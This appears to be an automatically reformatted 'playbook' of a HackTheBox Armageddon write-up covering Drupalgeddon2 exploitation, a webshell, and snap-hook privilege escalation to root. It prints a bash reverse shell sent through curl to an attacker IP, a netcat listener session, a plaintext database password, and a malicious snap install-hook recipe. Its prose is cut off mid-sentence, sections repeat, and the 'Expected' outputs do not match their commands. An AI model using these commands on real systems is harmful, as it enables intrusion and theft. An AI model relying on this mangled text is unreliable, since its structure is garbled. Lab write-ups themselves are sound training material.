# Armageddon - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-726E2EEC9BE43646`
> Repository: darth-web/HackTheBox
> Original path: Armageddon/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Armageddon/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Armageddon was a straightforward box that involved a Drupalgeddon2 exploit which is quite common. I was able to upload a webshell and run commands to get initial access. Once I got initial access, I was able to access the database where the admin hash, once cracked was reused. To escalate privileges to root, I was able to exploit the fact that the admin user is able to install snap packages as root.

## Concept

Armageddon was a straightforward box that involved a Drupalgeddon2 exploit which is quite common. I was able to upload a webshell and run commands to get initial access. Once I got initial access, I was able to access the database where the admin hash, once cracked was reused. To escalate privileges to root, I was able to exploit the fact that the admin user is able to install snap packages as root.

## Objective

Reproduce the documented solution for Armageddon - Linux (Easy) and recover the flag.

## Prerequisites

- Install: gem install highline; gem install fpm

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 80 (HTTP)
- Gaining User Foothold
- Gaining User Foothold (command 2)

## Tools

nmap, gobuster, curl, netcat, python, file, hashcat, docker

## Phases

### enumeration: Enumeration

I began Enumeration with a Rustscan scan on the target, picking up open ports which were then fed to Nmap for a more thorough scan This resulted in two ports - 22 (SSH) and 80 (HTTP). I initially targeted Port 80 as SSH isn't usually a priority (I usually try password guessing - admin, root, box name and default passwords and they didn't work this time around). However, the Nmap scan actually pulled down the drupaluser credential with the associated password which I will attempt to login as shor

**Expected:** rustscan -a $machine_IP -- -A -sV -sC -T4 -v

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A  - Aggresive Scan Options
-vv - Verbosity level

.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open $machine_IP:22
O

### analysis: Port 80 (HTTP)

I then ran Gobuster to full enumerate HTTP and any sub-directories that were hidden. The Nmap scan reported that the target was running version 7 but changelog.txt was more helpful as it provided valuable information about the specific version of Drupal 7 and I was able to enumerate information about latest security patches. Researching that particular version of Drupal provided more information about the Drupalgeddon2 exploit. The webpage on port 80 involved creating an account but it also requ

```bash
gobuster dir -u $machine_IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -k -x php,txt,css,js
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://$machine_IP
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Extensions:              php,txt,css,js
[+] Timeout:                 10s
===============================================================
2022/02/25 19:51:10 Starting gobuster in directory enumeration mode
===============================================================
/index.php            (Status: 200) [Size: 7440]
/misc                 (Status: 301) [Size: 233] [--> http://$machine_IP/misc/]
/themes               (Status: 301) [Size: 235] [--> http://$machine_IP/themes/]
/modules              (Status: 301) [Size: 236] [--> http://$machine_IP/modules/]
/scripts              (Status: 301) [Size: 236] [--> http://$machine_IP/scripts/]
/sites                (Status: 301) [Size: 234] [--> http://$machine_IP/sites/]
/includes             (Status: 301) [Size: 237] [--> http://$machine_IP/includes/]
/install.php          (Status: 200) [Size: 3172]
/profiles             (Status: 301) [Size: 237] [--> http://$machine_IP/profiles/]
/update.php           (Status: 403) [Size: 4057]
/README.txt           (Status: 200) [Size: 5382]
/robots.txt           (Status: 200) [Size: 2189]
/INSTALL.txt          (Status: 200) [Size: 17995]
/cron.php             (Status: 403) [Size: 7388]
/LICENSE.txt          (Status: 200) [Size: 18092]
/CHANGELOG.txt        (Status: 200) [Size: 111613]
/xmlrpc.php           (Status: 200) [Size: 42]
/COPYRIGHT.txt        (Status: 200) [Size: 1481]
/UPGRADE.txt          (Status: 200) [Size: 10123]
/authorize.php        (Status: 403) [Size: 2824]
```

### exploitation: Gaining User Foothold

Having installed Highline, a dependency for the script to run, I was able to get a break through Since I was able to demonstrate that the curl command could be modified to leak information, I was able to extend this further I picked this up with a netcat listener and was logged in as the Apache entity Despite being unable to access the /home directory due to insufficient permissions, I was able to read the /etc file and determine that there was a legitimate user named Brucetherealadmin I went to

```bash
curl -G --data-urlencode "c=bash -i >& /dev/tcp/$HTB_IP/443 0>&1" 'http://$machine_IP/shell.php'
```

**Expected:** gem install highline

ruby drupalgeddon2.rb http://$machine_IP
[*] --==[::#Drupalggedon2::]==--
--------------------------------------------------------------------------------
[i] Target : http://$machine_IP/
--------------------------------------------------------------------------------
[+] Found  : http://$machine_IP/CHANGELOG.txt    (HTTP Response: 200)
[+] Drupal!: v7.56
--------------------------------------------------------------------------------
[*] Testing: Form   (user/password)
[+] Result : Form valid
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
[*] Testing: Clean URLs
[!] Result : Clean URLs disabled (HTTP Response: 404)
[i] Isn't an issue for Drupal v7.x
--------------------------------------------------------------------------------
[*] Testing: Code Execution   (Method: name)
[i] Payload: echo DPDCPLVM
[+] Result : DPDCPLVM
[+] Good News Everyone! Target seems to be exploitable (Code execution)! w00hooOO!
---------------------------

### exploitation: Gaining User Foothold (command 2)

Having installed Highline, a dependency for the script to run, I was able to get a break through Since I was able to demonstrate that the curl command could be modified to leak information, I was able to extend this further I picked this up with a netcat listener and was logged in as the Apache entity Despite being unable to access the /home directory due to insufficient permissions, I was able to read the /etc file and determine that there was a legitimate user named Brucetherealadmin I went to

```bash
nc -lvnp 443
listening on [any] 443 ...
connect to [$HTB_IP] from (UNKNOWN) [$machine_IP] 40240
bash: no job control in this shell
bash-4.2$ id
id
uid=48(apache) gid=48(apache) groups=48(apache) context=system_u:system_r:httpd_t:s0
```

**Expected:** gem install highline

ruby drupalgeddon2.rb http://$machine_IP
[*] --==[::#Drupalggedon2::]==--
--------------------------------------------------------------------------------
[i] Target : http://$machine_IP/
--------------------------------------------------------------------------------
[+] Found  : http://$machine_IP/CHANGELOG.txt    (HTTP Response: 200)
[+] Drupal!: v7.56
--------------------------------------------------------------------------------
[*] Testing: Form   (user/password)
[+] Result : Form valid
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
[*] Testing: Clean URLs
[!] Result : Clean URLs disabled (HTTP Response: 404)
[i] Isn't an issue for Drupal v7.x
--------------------------------------------------------------------------------
[*] Testing: Code Execution   (Method: name)
[i] Payload: echo DPDCPLVM
[+] Result : DPDCPLVM
[+] Good News Everyone! Target seems to be exploitable (Code execution)! w00hooOO!
---------------------------

### exploitation: Gaining User Foothold (command 3)

Having installed Highline, a dependency for the script to run, I was able to get a break through Since I was able to demonstrate that the curl command could be modified to leak information, I was able to extend this further I picked this up with a netcat listener and was logged in as the Apache entity Despite being unable to access the /home directory due to insufficient permissions, I was able to read the /etc file and determine that there was a legitimate user named Brucetherealadmin I went to

```bash
mysql -e 'show tables;' -u drupaluser -p 'CQHEy@9M*m23gBVj' drupal
```

**Expected:** gem install highline

ruby drupalgeddon2.rb http://$machine_IP
[*] --==[::#Drupalggedon2::]==--
--------------------------------------------------------------------------------
[i] Target : http://$machine_IP/
--------------------------------------------------------------------------------
[+] Found  : http://$machine_IP/CHANGELOG.txt    (HTTP Response: 200)
[+] Drupal!: v7.56
--------------------------------------------------------------------------------
[*] Testing: Form   (user/password)
[+] Result : Form valid
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
[*] Testing: Clean URLs
[!] Result : Clean URLs disabled (HTTP Response: 404)
[i] Isn't an issue for Drupal v7.x
--------------------------------------------------------------------------------
[*] Testing: Code Execution   (Method: name)
[i] Payload: echo DPDCPLVM
[+] Result : DPDCPLVM
[+] Good News Everyone! Target seems to be exploitable (Code execution)! w00hooOO!
---------------------------

### privilege_escalation: Privilege Escalation to Root

This was a very frustrating process and ended up taking far too long for an easy box but I ended up learning a lot out of it! GTFO Bins was my starting point for this process. A pre-requisite to generating the package is having fpm and I was able to install it with gem I started by copying and running the default package Running the command resulted in a xxx_1.0_all.snap file and redirected me to a /tmp sub-directory Following this, I opened a Python Server on Port 80 and picked it up from the v

Documented artifact:
COMMAND=id
cd $(mktemp -d)
mkdir -p meta/hooks
printf '#!/bin/sh\n%s; false' "$COMMAND" >meta/hooks/install
chmod +x meta/hooks/install
fpm -n xxxx -s dir -t snap -a all meta

**Expected:** gem install fpm
fp --version
...
sudo snap install test.snap --dangerous --devmode

### privilege_escalation: Privilege Escalation to Root (command 2)

This was a very frustrating process and ended up taking far too long for an easy box but I ended up learning a lot out of it! GTFO Bins was my starting point for this process. A pre-requisite to generating the package is having fpm and I was able to install it with gem I started by copying and running the default package Running the command resulted in a xxx_1.0_all.snap file and redirected me to a /tmp sub-directory Following this, I opened a Python Server on Port 80 and picked it up from the v

```bash
curl {target_ip}/xxxx_1.0_all.snap -o test.snap

[brucetherealadmin@armageddon ~]$ ls
test.snap  user.txt
[brucetherealadmin@armageddon ~]$ sudo snap install test.snap --dangerous --devmode
```

**Expected:** gem install fpm
fp --version
...
sudo snap install test.snap --dangerous --devmode

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Armageddon/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Armageddon/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
